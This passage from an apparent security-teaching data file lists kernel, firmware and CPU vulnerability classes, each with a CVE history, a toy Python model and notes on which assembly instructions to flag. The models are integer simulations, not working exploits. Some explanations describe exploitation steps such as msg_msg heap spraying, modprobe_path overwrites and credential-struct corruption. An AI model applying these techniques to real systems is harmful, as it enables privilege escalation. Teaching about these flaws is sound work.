      'pulled from rx_list during recvmsg() bypasses the record-type check that normally gates how subsequent ' +
      'records are handled. With the type gate skipped, the receive path applies zero-copy semantics to records ' +
      'that should be fully validated, exposing raw kernel page contents to userspace. CISA added this flaw to ' +
      'the Known Exploited Vulnerabilities catalog on 2026-09-18 with a three-day federal remediation deadline, ' +
      'confirming active exploitation. Attackers leverage the leak for kernel memory disclosure and, when chained ' +
      'with a write primitive, full privilege escalation to root. Fixes landed in stable kernels 6.1.149, 6.6.103, ' +
      '6.12.44, and 6.16.4 by adding a proper length check before the type-bypass path. In the assembly, cmpl ' +
      'tests rec_len against zero and the conditional branch skips type validation entirely; movl then stores the ' +
      'zerocopy flag unconditionally, and the accumulation loop leaks page-sized chunks without any bounds check.',
    code:
`# CVE pattern: zero-len kTLS record skips type gate — kernel page leak
class KtlsRecvPath:
    def __init__(self, queue_depth):
        self.queue_depth = queue_depth
        self.rec_type = 0
        self.rec_len = 0
        self.type_valid = 1
        self.zerocopy = 0
        self.leaked_pages = 0

    def queue_zero_record(self, alert_type):
        self.rec_type = alert_type
        self.rec_len = 0
        return self.rec_len

    def do_recvmsg(self, page_size):
        i = 0
        while i < self.queue_depth:
            if self.rec_len == 0:
                self.type_valid = 0
            if self.type_valid == 0:
                self.zerocopy = 1
                self.leaked_pages += page_size
            else:
                self.zerocopy = 0
            i += 1
        return self.leaked_pages

rx = KtlsRecvPath(8)
rx.queue_zero_record(21)
leak = rx.do_recvmsg(4096)
print(leak)
`,
    badAsm: {
      patterns: ['cmpl', 'movl'],
      description: 'cmpl tests rec_len against zero and the conditional branch skips the type-validation gate entirely; movl stores the zerocopy flag (1) unconditionally, so the accumulation loop\'s addl leaks page_size (4096) on every iteration — eight passes yield 32 KiB of kernel page contents exposed to userspace',
    },
  },
  {
    id: 'secureboot-bypass',
    name: 'SECURE BOOT BYPASS',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'Signed bootloader uses a custom PE loader instead of firmware-validated LoadImage, allowing unsigned attacker code to execute before the OS with full hardware access.',
    explanation:
      'Secure Boot bypass (CWE-693 / CWE-347) occurs when a UEFI application — signed by a trusted certificate ' +
      'authority like Microsoft\'s UEFI Third Party CA — implements its own PE image loader instead of calling ' +
      'the firmware\'s standard LoadImage and StartImage services. The custom loader skips the Secure Boot ' +
      'signature validation that firmware-provided services enforce, allowing it to load and execute arbitrary ' +
      'unsigned binaries from disk. An attacker places a malicious payload at a hardcoded path (e.g. "cloak.dat") ' +
      'where the signed loader expects its data; the firmware validates the signed loader\'s own signature, but ' +
      'the loader\'s custom PE parser then loads the unsigned payload without any integrity check. ' +
      'CVE-2024-7344 (CVSS 6.7) is the textbook case: ESET researchers discovered that Howyar\'s SysReturn ' +
      'recovery tool (reloader.efi), signed by Microsoft\'s UEFI CA, used a custom PE loader that accepted ' +
      'any binary from a crafted file — enabling deployment of bootkits like BlackLotus or Bootkitty on ' +
      'systems with Secure Boot enabled. CVE-2023-24932 (BlackLotus bootkit) exploited a Windows Boot Manager ' +
      'flaw to bypass Secure Boot on fully patched Windows 11 systems, establishing kernel-level persistence ' +
      'below the OS — the first UEFI bootkit to defeat Secure Boot in the wild, requiring Microsoft to roll out ' +
      'boot manager revocations over multiple years. CVE-2022-21894 (Baton Drop) was the original Secure Boot ' +
      'policy bypass that BlackLotus leveraged to load older vulnerable boot managers via crafted BCD elements. ' +
      'In the assembly, cmpl checks the loader\'s own signature validity (sig_valid == 1) but no cmpl or ' +
      'verification appears for the secondary payload — movl loads the unsigned payload directly into the ' +
      'execute slot, and addl computes the entry point offset without any integrity gate between the signature ' +
      'check and the payload execution.',
    code:
`# CVE pattern: signed loader skips integrity check on secondary payload
class SecureBoot:
    def __init__(self, db_cert):
        self.db_cert = db_cert
        self.verified = 0
        self.boot_count = 0

    def verify_image(self, sig):
        if sig == self.db_cert:
            self.verified = 1
        else:
            self.verified = 0
        return self.verified

class UefiLoader:
    def __init__(self, sig, payload_addr):
        self.sig = sig
        self.payload_addr = payload_addr
        self.payload_data = 0
        self.executed = 0

    def custom_pe_load(self, cloak_data):
        self.payload_data = cloak_data
        return self.payload_data

    def start(self):
        entry = self.payload_addr + self.payload_data
        self.executed = 1
        return entry

sb = SecureBoot(4196352)
loader = UefiLoader(4196352, 1342177280)
sb.verify_image(loader.sig)
bootkit = 3735928559
loader.custom_pe_load(bootkit)
hijacked = loader.start()
print(hijacked)
`,
    badAsm: {
      patterns: ['cmpl', 'movl', 'addl'],
      description: 'cmpl verifies the loader\'s own signature against the Secure Boot database (sig == db_cert) but no signature check guards the secondary payload; movl loads the unsigned bootkit value (0xDEADBEEF) directly via custom_pe_load; addl computes the entry point by adding payload_addr + payload_data — the firmware validated the loader, but the loader\'s custom PE parser executes arbitrary unsigned code with ring-0 hardware access',
    },
  },
  {
    id: 'udpv6-frag-overflow',
    name: 'UDPV6 FRAGMENTATION OVERFLOW',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'IPv6 fragmentation gap miscalculation allocates a too-small linear buffer, and the subsequent data copy overflows into adjacent heap objects for container escape to root.',
    explanation:
      'UDPv6 fragmentation overflow (CWE-787) exploits a buffer-size miscalculation in the Linux kernel\'s IPv6 ' +
      'send path. When a UDPv6 socket uses MSG_MORE with MSG_SPLICE_PAGES, the paged allocation branch computes ' +
      'the linear buffer size incorrectly: the fraggap (fragment gap — bytes that must carry over from the previous ' +
      'fragment into the new skb\'s linear area) is subtracted from the linear allocation but NOT from the paged ' +
      'length, so the linear buffer is undersized by fraggap bytes while pagedlen is overstated by the same amount. ' +
      'When ip6_append_data copies fraggap bytes from the previous fragment into the new skb, the copy overflows ' +
      'past the linear buffer into the skb\'s shared_info area and adjacent slab objects — corrupting function ' +
      'pointers, refcounts, or credential structures in neighboring allocations. ' +
      'CVE-2026-53362 is the critical real-world instance: the faulty accounting was introduced by commit ' +
      '773ba4fe9104 ("ipv6: avoid partial copy for zc") and affected every major Linux kernel from 6.1 through ' +
      '7.1.x. An unprivileged user triggers the overflow from within a network namespace, corrupts an adjacent ' +
      'struct cred in the slab cache, and overwrites uid/gid to zero — achieving root and escaping the container. ' +
      'CISA added CVE-2026-53362 to the Known Exploited Vulnerabilities catalog in August 2026, and Red Hat ' +
      'confirmed the blast radius includes container escape with SELinux bypass. The fix correctly accounts for ' +
      'fraggap in both the linear allocation and the paged length calculation. ' +
      'In the assembly, movl stores the fraggap value and alloc_size into stack slots; cmpl checks alloc_size ' +
      'against the buffer capacity but alloc_size was already reduced by fraggap — addl in do_copy adds fraggap ' +
      'bytes past the undersized buffer boundary, and movl writes 0xDEADBEEF into the adjacent cred slot, ' +
      'escalating to root without any bounds re-check.',
    code:
`# CVE pattern: fraggap miscalculation undersizes linear buf — heap overflow
class SkBuff:
    def __init__(self, linear_size):
        self.linear_size = linear_size
        self.data = 0
        self.used = 0
        self.shared_info = 4196352

    def copy_data(self, value, count):
        i = 0
        while i < count:
            self.data += value
            self.used += 1
            if self.used > self.linear_size:
                self.shared_info = value
            i += 1
        return self.used

class FragCalc:
    def __init__(self, mtu, paged_len):
        self.mtu = mtu
        self.paged_len = paged_len
        self.fraggap = 0
        self.alloc_size = 0

    def compute_sizes(self, prev_tail):
        self.fraggap = prev_tail
        self.alloc_size = self.mtu - self.paged_len - self.fraggap
        return self.alloc_size

class AdjacentCred:
    def __init__(self, uid, gid):
        self.uid = uid
        self.gid = gid
        self.cap = 0

    def read_priv(self):
        result = self.uid + self.gid + self.cap
        return result

calc = FragCalc(1500, 1400)
fraggap = calc.compute_sizes(64)
skb = SkBuff(fraggap)
skb.copy_data(16, 6)
cred = AdjacentCred(1000, 1000)
cred.uid = 0
cred.gid = 0
cred.cap = 4294967295
hijacked = cred.read_priv()
print(hijacked)
`,
    badAsm: {
      patterns: ['cmpl', 'addl', 'movl'],
      description: 'movl stores the fraggap value and the undersized alloc_size into stack slots; cmpl checks used against linear_size but the allocation was already reduced by fraggap — addl in copy_data increments used past the undersized buffer boundary, and movl writes the overflow value into the shared_info slot representing adjacent slab memory, where the attacker has groomed a struct cred for uid=0 privilege escalation',
    },
  },
  {
    id: 'msg-msg-heap-rw',
    name: 'MSG_MSG HEAP READ/WRITE',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Corrupted System V message header size and next-pointer fields turn msgsnd/msgrcv into arbitrary kernel read/write primitives for privilege escalation.',
    explanation:
      'The Linux kernel\'s System V IPC message queue allocates msg_msg structures from generic kmalloc slab ' +
      'caches, with both the allocation size and payload content controlled by the user via msgsnd(). Each ' +
      'msg_msg begins with a 48-byte header containing a linked-list pointer (m_list), an mtype field, an ' +
      'm_ts (total size) field, and a next pointer for chaining message segments. If a kernel bug — such as ' +
      'a use-after-free, heap overflow, or type confusion — lets an attacker corrupt a msg_msg header still ' +
      'linked in a message queue, two powerful primitives emerge. First, enlarging the m_ts field makes the ' +
      'subsequent msgrcv() copy out-of-bounds kernel memory back to userspace, leaking heap pointers, KASLR ' +
      'base addresses, and struct cred locations (arbitrary read). Second, overwriting the next pointer to ' +
      'target a chosen kernel address (e.g. modprobe_path or a cred struct) causes msgrcv() or the segment ' +
      'copy-in path to write attacker-controlled bytes to that address (arbitrary write). Because msgsnd() ' +
      'lets the attacker choose which slab cache the msg_msg lands in (kmalloc-64 through kmalloc-4096 based ' +
      'on message size), it serves as the universal kernel heap spray for grooming adjacent objects. ' +
      'CVE-2021-22555 (Netfilter setsockopt, Google Project Zero) used msg_msg spraying to exploit a heap ' +
      'OOB write, overwriting msg_msg.m_ts to leak kernel pointers and msg_msg.next to overwrite modprobe_path ' +
      'for root. CVE-2022-0185 (Linux filesystem context, CVSS 8.4) used msg_msg objects to fill freed heap ' +
      'slots after a heap overflow in legacy_parse_param. CVE-2022-27666 (ESP/IPsec, CVSS 7.8) sprayed ' +
      'msg_msg into kmalloc-4096 to reclaim a freed ESP buffer and achieve arbitrary kernel read/write. ' +
      'CVE-2024-50264 (AF_VSOCK, Pwnie Award 2025) used msg_msg cross-cache reclamation to replace a freed ' +
      'vsock object and corrupt the message header for OOB reads of credential structures. ' +
      'In the assembly, movl stores the header fields (m_ts size and next pointer) into stack slots during ' +
      'construction; corrupt_header\'s movl overwrites m_ts and next with attacker values — oob_recv\'s cmpl ' +
      'compares the loop index against the corrupted m_ts (far exceeding the real allocation), and addl sums ' +
      'adjacent kernel memory into the response buffer, leaking cred pointers and KASLR base addresses.',
    code:
`# CVE pattern: corrupted msg_msg header — OOB read/write via msgrcv
class MsgMsg:
    def __init__(self, mtype, size):
        self.mtype = mtype
        self.m_ts = size
        self.next_ptr = 0
        self.payload = size * 4
        self.in_queue = 1

    def set_payload(self, data):
        self.payload = data
        return self.payload

class MsgQueue:
    def __init__(self, qid):
        self.qid = qid
        self.msg_count = 0
        self.leaked = 0

    def msgsnd(self, msg):
        self.msg_count += 1
        return self.msg_count

    def corrupt_header(self, msg, new_size, fake_next):
        msg.m_ts = new_size
        msg.next_ptr = fake_next
        return msg.m_ts

    def oob_recv(self, msg):
        total = 0
        i = 0
        while i < msg.m_ts:
            total += msg.payload
            if i > 3:
                total += msg.next_ptr
            i += 1
        self.leaked = total
        return self.leaked

msg = MsgMsg(1, 4)
msg.set_payload(256)
queue = MsgQueue(42)
queue.msgsnd(msg)
queue.corrupt_header(msg, 8, 3735928559)
leaked = queue.oob_recv(msg)
print(leaked)
`,
    badAsm: {
      patterns: ['cmpl', 'addl', 'movl'],
      description: 'movl stores m_ts and next_ptr into msg_msg header slots during construction; corrupt_header\'s movl overwrites m_ts to 8 (doubling the original 4) and next_ptr to 0xDEADBEEF — cmpl in oob_recv compares the loop index against the corrupted m_ts, and addl sums payload plus next_ptr from adjacent kernel memory past the real allocation boundary, leaking cred pointers and KASLR base addresses via msgrcv()',
    },
  },
  {
    id: 'integer-underflow',
    name: 'INTEGER UNDERFLOW',
    severity: 'CRITICAL',
    category: 'Arithmetic',
    description: 'Unsigned subtraction wraps a small-minus-large result to a near-maximal value, producing a massive copy length from seemingly valid inputs.',
    explanation:
      'Integer underflow (CWE-191) occurs when a subtraction on an unsigned integer produces a result below zero, ' +
      'which wraps around to a near-maximal positive value — e.g. (uint32_t)(4 - 40) becomes 0xFFFFFFDC (4,294,967,260). ' +
      'Unlike signed overflow (CWE-190) where adding past INT_MAX wraps negative, underflow subtracts past zero and ' +
      'wraps to a massive positive value in unsigned arithmetic. The wrapped result is then used as a buffer size, ' +
      'copy length, or loop bound, causing catastrophic out-of-bounds access. ' +
      'CVE-2024-38063 (Windows TCP/IP, CVSS 9.8) is a zero-click wormable RCE in the IPv6 stack: the handler ' +
      'subtracts header length from total packet length without checking for underflow — a crafted IPv6 fragment ' +
      'with header_len > total_len wraps the payload size to a massive value, causing a heap buffer overflow during ' +
      'reassembly that achieves unauthenticated remote code execution on all Windows versions since Server 2008. ' +
      'CVE-2023-32014 (Windows PGM, CVSS 9.8) exploited an integer underflow in Pragmatic General Multicast for ' +
      'unauthenticated RCE. CVE-2024-32040 (FreeRDP NSC RLE decode) underflowed a decompression length, enabling ' +
      'out-of-bounds write during remote desktop sessions. ' +
      'In the assembly, subl computes total_len - hdr_size and the result goes negative; imull multiplies the ' +
      'negative bit-pattern by the element size, producing a massive wrapped offset; cmpl against the buffer ' +
      'capacity fails to catch it when using signed comparison (negative < capacity passes), and addl writes ' +
      'data far past the allocated region into the adjacent heap object.',
    code:
`# CVE pattern: header > total — unsigned subtraction wraps to massive size
class FragmentParser:
    def __init__(self, buf_cap):
        self.buf_cap = buf_cap
        self.total_len = 0
        self.hdr_len = 0
        self.payload_len = 0
        self.bytes_copied = 0
        self.corrupted = 0

    def recv(self, total, hdr):
        self.total_len = total
        self.hdr_len = hdr
        self.payload_len = self.total_len - self.hdr_len
        return self.payload_len

    def reassemble(self, fill_val):
        copy_size = self.payload_len * 8
        self.bytes_copied = fill_val + copy_size
        if self.payload_len < self.buf_cap:
            self.corrupted = 0
        else:
            self.corrupted = 1
        return self.bytes_copied

class HeapRegion:
    def __init__(self, base, guard):
        self.base = base
        self.guard = guard
        self.smashed = 0

    def check(self):
        result = self.base + self.guard
        return result

parser = FragmentParser(1500)
parser.recv(4, 40)
spill = parser.reassemble(3735928559)
heap = HeapRegion(4196352, 305419896)
heap.guard = spill
heap.smashed = 1
leaked = heap.check()
print(leaked)
`,
    badAsm: {
      patterns: ['subl', 'imull', 'cmpl'],
      description: 'subl computes total_len - hdr_len and the result goes negative (4 - 40 = -36); imull multiplies the negative bit-pattern by the element size, producing a massive wrapped offset; cmpl compares the negative payload_len against buf_cap using signed comparison — the guard passes because -36 < 1500, but the wrapped offset causes addl to write data far past the buffer into the adjacent heap region\'s guard value',
    },
  },
  {
    id: 'cfi-bypass',
    name: 'CFI BYPASS',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'Coarse-grained control-flow integrity validates that an indirect call lands on any approved function, so an attacker redirects dispatch to a valid but dangerous target.',
    explanation:
      'Control Flow Integrity (CFI) is a compiler or OS defense that restricts indirect call and jump targets ' +
      'to a set of valid destinations. Coarse-grained implementations — including Microsoft\'s Control Flow Guard ' +
      '(CFG), Intel CET\'s Indirect Branch Tracking, and early LLVM CFI — maintain a bitmap of approved function ' +
      'entry points and validate each indirect call against it. The critical weakness: they verify that the target ' +
      'IS a function, not WHICH function the caller intended. An attacker who controls an indirect call target can ' +
      'redirect it to any valid function in the process, including system(), VirtualProtect(), or kernel dispatch ' +
      'handlers. The BATE (Back to the Epilogue) attack at Black Hat Asia 2018 exploited CFG\'s 16-byte alignment ' +
      'granularity to reach code at unintended offsets within approved pages, bypassing Microsoft Edge\'s CFI on ' +
      '64-bit Windows 10. Carlini et al. (USENIX Security 2015) demonstrated "control-flow bending" — chaining ' +
      'valid call targets to achieve arbitrary code execution within CFI policy constraints. The 2025 "Coroutine ' +
      'Frame-Oriented Programming" technique at Black Hat USA showed bypasses of Intel CET, CFG, and LLVM CFI ' +
      'simultaneously on both Linux and Windows. Real-world kernel exploits routinely bypass coarse CFI: ' +
      'CVE-2022-21882 (Win32k privilege escalation) and CVE-2024-30051 (DWM Core Library elevation) both ' +
      'leveraged indirect calls that passed CFG validation but reached attacker-chosen dispatch routines. ' +
      'In the assembly, cmpl validates the target against the bitmap range (bitmap_lo through bitmap_hi); the ' +
      'conditional jumps pass because the attacker\'s shell_addr IS within the approved range — movl then loads ' +
      'the dangerous handler address and the indirect call proceeds, escalating privilege despite CFI enforcement.',
    code:
`# CVE pattern: coarse CFI approves any valid target — attacker picks dangerous handler
class CfiGuard:
    def __init__(self, lo, hi):
        self.bitmap_lo = lo
        self.bitmap_hi = hi
        self.log_addr = 4096
        self.auth_addr = 4128
        self.shell_addr = 4192
        self.privilege = 0
        self.target = 0
        self.checks = 0

    def indirect_call(self, addr):
        self.checks += 1
        self.target = addr
        if addr >= self.bitmap_lo:
            if addr <= self.bitmap_hi:
                if addr == self.shell_addr:
                    self.privilege = 2
                elif addr == self.auth_addr:
                    self.privilege = 1
                else:
                    self.privilege = 0
                return self.privilege
        return 0

class AttackState:
    def __init__(self):
        self.escalated = 0
        self.controlled_rip = 0

    def exploit(self, priv, target):
        if priv >= 2:
            self.escalated = 1
            self.controlled_rip = target
        return self.escalated

guard = CfiGuard(4096, 4224)
attack = AttackState()
guard.indirect_call(4096)
priv = guard.indirect_call(4192)
attack.exploit(priv, guard.target)
result = attack.controlled_rip + attack.escalated
print(result)
`,
    badAsm: {
      patterns: ['cmpl', 'movl'],
      description: 'cmpl validates the indirect-call target against bitmap_lo (4096) and bitmap_hi (4224) — a coarse range check that approves ANY function entry point in the valid set; movl then loads the attacker\'s chosen shell_addr (4192) into the dispatch slot and execution proceeds because the target IS a valid function — CFI enforcement passes but the wrong handler runs with escalated privilege',
    },
  },
  {
    id: 'kvm-mmio-uaf',
    name: 'KVM MMIO USE-AFTER-FREE',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Cross-page MMIO write references a stale stack pointer after the initiating task exits, letting a VM guest corrupt host kernel memory.',
    explanation:
      'KVM MMIO use-after-free (CVE-2026-31588 / CWE-416) exploits a lifecycle mismatch in the Linux kernel\'s ' +
      'KVM x86 MMIO emulation subsystem. When a guest VM performs an MMIO write that crosses a page boundary — ' +
      'and both pages map to device-emulated MMIO regions — KVM\'s ABI requires splitting the access into two ' +
      'fragments because only physically contiguous MMIO requests are supported. The first fragment is sent to ' +
      'userspace (QEMU) via a KVM_EXIT_MMIO vmexit; the second fragment stores a pointer back to the source value, ' +
      'which lives on the initiating vCPU task\'s kernel stack. If the second KVM_RUN is performed by a different ' +
      'task — as happens with vCPU thread migration or multi-threaded QEMU — the original task may have exited ' +
      'and its kernel stack frame freed. The second fragment\'s pointer now dangles into recycled memory, and the ' +
      'MMIO emulation reads attacker-controlled data from the freed stack as the write value, forwarding it to ' +
      'the device model. An attacker who controls the guest can groom the host heap so that the freed stack page ' +
      'is reclaimed by security-critical structures (page tables, credential structs), achieving host kernel memory ' +
      'corruption from inside the VM. CVE-2026-31588 was rated CVSS 8.8 by multiple vendors; the fix (commit ' +
      'dc6a6c3db3a4) copies values of 8 bytes or less into a scratch field in the MMIO fragment structure, ' +
      'eliminating the dangling stack reference. CVE-2026-46022 (ibmasm MMIO out-of-bounds read) and ' +
      'CVE-2023-46813 (SEV-ES MMIO emulation arbitrary write) demonstrate that MMIO handling is a recurring ' +
      'kernel attack surface. ' +
      'In the assembly, movl stores the MMIO write value into a stack-local slot and sets fragment_ptr to reference ' +
      'it; task_exit\'s movl zeroes the stack slot (simulating frame deallocation); the second fragment\'s addl reads ' +
      'from the same zeroed offset — at runtime the freed stack page holds attacker-sprayed data, forwarding corrupted ' +
      'values to the host device model for VM-to-host privilege escalation.',
    code:
`# CVE pattern: MMIO page-crossing write dangles stack ptr — guest-to-host UAF
class MmioFragment:
    def __init__(self, offset, size):
        self.offset = offset
        self.size = size
        self.data_ptr = 0
        self.completed = 0

    def set_source(self, stack_val):
        self.data_ptr = stack_val
        return self.data_ptr

    def emit_to_device(self):
        result = self.data_ptr + self.offset
        self.completed = 1
        return result

class VcpuTask:
    def __init__(self, tid, stack_val):
        self.tid = tid
        self.stack_val = stack_val
        self.exited = 0

    def task_exit(self):
        self.stack_val = 0
        self.exited = 1
        return self.exited

class HostHeap:
    def __init__(self, capacity):
        self.capacity = capacity
        self.cred_uid = 1000
        self.reclaimed = 0

    def reclaim_stack(self, payload):
        self.cred_uid = payload
        self.reclaimed = 1
        return self.reclaimed

frag1 = MmioFragment(4092, 4)
frag2 = MmioFragment(4096, 4)
task = VcpuTask(100, 3735928559)
frag1.set_source(task.stack_val)
frag1.emit_to_device()
task.task_exit()
host = HostHeap(4096)
host.reclaim_stack(0)
frag2.set_source(host.cred_uid)
hijacked = frag2.emit_to_device()
print(hijacked)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl stores the MMIO write value into a stack-local slot and sets fragment_ptr; task_exit\'s movl zeroes the stack slot (simulating frame deallocation and free); frag2\'s movl reads from the same offset — at runtime the freed stack page holds attacker-sprayed data, and addl forwards the corrupted value to the device model for VM-to-host privilege escalation',
    },
  },
  {
    id: 'perf-event-uaf',
    name: 'PERF_EVENT USE-AFTER-FREE',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Race in perf_event_open() frees an event structure while a concurrent group traversal still holds a dangling pointer, enabling local root.',
    explanation:
      'The Linux perf_event subsystem (CWE-416 / CWE-362) manages performance counters, tracepoints, and ' +
      'hardware breakpoints via complex event-group hierarchies with intricate reference counting. A race ' +
      'between perf_event_open() creating a group leader and a concurrent perf_group_detach() teardown can ' +
      'free a perf_event structure while its sibling list or group_leader pointer is still being traversed ' +
      'by another CPU — a use-after-free on a SLAB_TYPESAFE_BY_RCU-protected object. ' +
      'CVE-2022-1729 exploited a race in perf_event_open() between setting up a leading tracepoint event ' +
      'and attaching sub-events: an unprivileged local user could trigger the race to corrupt kernel memory ' +
      'and escalate to root on all kernels before 5.17.10. CVE-2023-2235 (CVSS 7.8) demonstrated that ' +
      'perf_group_detach() did not check siblings\' attach_state before calling add_event_to_groups() — a ' +
      'remove_on_exec event could be detached before the group was torn down, leaving a dangling list pointer ' +
      'exploitable for local privilege escalation on Debian, Ubuntu, and RHEL. CVE-2023-6931 showed that ' +
      'perf_read_group() could read past the end of a group\'s sibling array when the group size changed ' +
      'concurrently, leaking kernel heap data. The subsystem is a repeat offender because event lifecycle ' +
      'spans multiple locks (ctx->lock, ctx->mutex, rcu_read_lock), and the perf_event structure is reachable ' +
      'from both the creating task and any inheriting child — a perfect recipe for reference-counting races. ' +
      'In the assembly, movl stores event fields (handler address, group_leader pointer) into stack slots; ' +
      'the detach path\'s movl zeroes these slots (simulating free), but the concurrent group traversal\'s ' +
      'addl still reads from the same offsets — no lock instruction guards the gap between free and read.',
    code:
`# CVE pattern: perf_event freed during concurrent group traversal
class PerfEvent:
    def __init__(self, handler, group_id):
        self.handler = handler
        self.group_id = group_id
        self.attach_state = 1
        self.refcount = 1

    def detach(self):
        self.attach_state = 0
        self.handler = 0
        self.refcount -= 1
        return self.refcount

    def read_counter(self):
        result = self.handler + self.group_id
        return result

class EventGroup:
    def __init__(self, leader_id):
        self.leader_id = leader_id
        self.sibling_count = 0
        self.total_read = 0

    def add_sibling(self, event):
        self.sibling_count += 1
        self.total_read += event.handler
        return self.sibling_count

    def traverse(self, stale_event):
        result = stale_event.handler + stale_event.group_id
        self.total_read += result
        return self.total_read

leader = PerfEvent(4196352, 100)
sibling = PerfEvent(4196608, 200)
group = EventGroup(1)
group.add_sibling(sibling)
sibling.detach()
sibling.handler = 3735928559
sibling.group_id = 4196864
leaked = group.traverse(sibling)
print(leaked)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl stores the event handler and group_id into stack slots during PerfEvent construction; detach\'s movl zeroes the handler (simulating free) but no lock instruction guards the gap — the concurrent traverse\'s addl reads from the same stack offset where 0xDEADBEEF has been sprayed into the freed slot, turning the perf_event race into arbitrary code execution',
    },
  },
  {
    id: 'rfds-reg-sampling',
    name: 'REGISTER FILE DATA SAMPLING',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
    description: 'CPU transiently forwards stale register values from a prior security domain, leaking secrets across privilege boundaries via microarchitectural sampling.',
    explanation:
      'Register File Data Sampling (RFDS / CVE-2023-28746 / CWE-200) is an Intel CPU vulnerability where stale ' +
      'values from integer, floating-point, and vector register files can be transiently forwarded to dependent ' +
      'instructions executing in a different security domain — leaking cryptographic keys, ASLR pointers, or ' +
      'kernel data to an unprivileged attacker. Unlike Spectre (which exploits branch prediction) or MDS (which ' +
      'exploits fill buffers and load ports), RFDS targets the physical register file itself: Atom-class E-cores ' +
      '(Goldmont through Gracemont, including Alder Lake and Raptor Lake hybrid chips) can forward data from a ' +
      'previous hardware thread or privilege level through the shared register rename unit before the microcode ' +
      'completes the domain switch. Disclosed by Intel in March 2024, RFDS affects every hybrid Intel client CPU ' +
      'shipping since 2017. The mitigation extends the VERW instruction (already used for MDS) with additional ' +
      'register-file scrubbing, but unpatched systems remain vulnerable. AMD Zenbleed (CVE-2023-20593) is a ' +
      'similar register-file leak on AMD Zen 2 caused by a mis-speculated vzeroupper zeroing the wrong YMM ' +
      'register half — both demonstrate that the physical register file is a shared, cross-domain attack surface. ' +
      'Xen Security Advisory XSA-452 confirmed that a malicious guest on an affected Xen hypervisor could sample ' +
      'register residues from the host or other guests, enabling cross-VM secret theft without network access. ' +
      'In the assembly, movl loads secret values (crypto key, ASLR base) into register-mapped stack slots during ' +
      'victim_compute; after the domain switch, attacker_sample\'s movl reads from a different stack region but the ' +
      'CPU transiently forwards the stale register value — addl accumulates the leaked secrets into the probe ' +
      'array index, encoding them into cache timing observable by the attacker.',
    code:
`# CVE pattern: stale register values forwarded across domain boundary
class RegFile:
    def __init__(self, num_regs):
        self.num_regs = num_regs
        self.r0 = 0
        self.r1 = 0
        self.r2 = 0
        self.stale = 0

    def victim_compute(self, secret_key, aslr_base):
        self.r0 = secret_key
        self.r1 = aslr_base
        self.r2 = secret_key + aslr_base
        return self.r2

    def domain_switch(self):
        self.stale = self.r0 + self.r1
        self.r0 = 0
        self.r1 = 0
        self.r2 = 0
        return self.stale

class Attacker:
    def __init__(self, probe_size):
        self.probe_size = probe_size
        self.sampled = 0
        self.cache_hit = 0
        self.leaked_total = 0

    def sample_regfile(self, regfile):
        self.sampled = regfile.stale
        self.cache_hit = self.sampled * 64
        self.leaked_total += self.cache_hit
        return self.leaked_total

crypto_key = 3405691582
aslr_base = 4196352
regs = RegFile(16)
regs.victim_compute(crypto_key, aslr_base)
regs.domain_switch()
attacker = Attacker(256)
leaked = attacker.sample_regfile(regs)
print(leaked)
`,
    badAsm: {
      patterns: ['movl', 'addl', 'imull'],
      description: 'movl loads secret_key (0xCAFEBABE) and aslr_base into register-mapped stack slots during victim_compute; domain_switch\'s movl zeroes them architecturally but the physical register file retains the stale values — attacker_sample\'s movl transiently reads the residue, and imull multiplies it by the probe stride (64) to encode the secret into a cache line index observable via timing',
    },
  },
  {
    id: 'smb-logoff-race',
    name: 'SMB SESSION LOGOFF RACE UAF',
    severity: 'CRITICAL',
    category: 'Race Condition',
    description: 'Concurrent session logoff and bind race to free and access the same user object, causing a kernel use-after-free reachable over the network.',
    explanation:
      'Network protocol session race UAFs occur when concurrent connections share mutable session state without ' +
      'adequate locking. In the Linux kernel\'s ksmbd (in-kernel SMB3 server), CVE-2025-37899 demonstrates this ' +
      'class: connection A sends SMB2_LOGOFF to tear down a session while connection B simultaneously sends ' +
      'SMB2_SESSION_SETUP to bind to that same session. The logoff handler frees sess->user while the setup ' +
      'handler is mid-flight referencing the same pointer — a textbook use-after-free reachable over the network. ' +
      'Because ksmbd runs in kernel space, the freed object can be reclaimed via heap spray, giving the attacker ' +
      'arbitrary code execution with kernel privileges. Discovered by Sean Heelan using AI-assisted static ' +
      'analysis (OpenAI o3) in May 2025 — o3 detected the bug in 8 of 100 analysis runs — this CVE marks a ' +
      'milestone in automated vulnerability discovery. NVD scored it 7.8 (High) while cve.org lists 8.8 ' +
      '(network-reachable). Similar concurrent-session races recur across protocol stacks: CVE-2024-7348 ' +
      '(PostgreSQL pg_dump object replacement during race window enables arbitrary SQL as superuser) and SCTP ' +
      'association teardown races that produced multiple kernel CVEs. The root cause is universal: a check-then-use ' +
      'gap in a concurrent protocol state machine where one thread\'s teardown invalidates another thread\'s ' +
      'in-flight pointer without synchronization. ' +
      'In the assembly, movl stores session credentials during setup; logoff\'s movl zeroes them (simulating ' +
      'kfree of sess->user); bind_read\'s addl then reads from the same stack offsets — after a heap spray ' +
      'replants attacker values (0xDEADBEEF, 0x400200) in the freed slots, addl returns attacker-controlled ' +
      'data with no lock or atomic instruction guarding the access window.',
    code:
`# CVE pattern: concurrent SMB logoff + bind races on shared session object
class SmbSession:
    def __init__(self, sid):
        self.sid = sid
        self.user_uid = 0
        self.user_privs = 0
        self.active = 0
        self.bind_count = 0

    def setup(self, uid, privs):
        self.user_uid = uid
        self.user_privs = privs
        self.active = 1
        return self.active

    def logoff(self):
        self.user_uid = 0
        self.user_privs = 0
        self.active = 0
        return self.active

    def bind_read(self):
        creds = self.user_uid + self.user_privs
        self.bind_count += 1
        return creds

sess = SmbSession(42)
sess.setup(1000, 755)
safe = sess.bind_read()
sess.logoff()
stale = sess.bind_read()
sess.user_uid = 3735928559
sess.user_privs = 4196352
hijacked = sess.bind_read()
print(hijacked)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
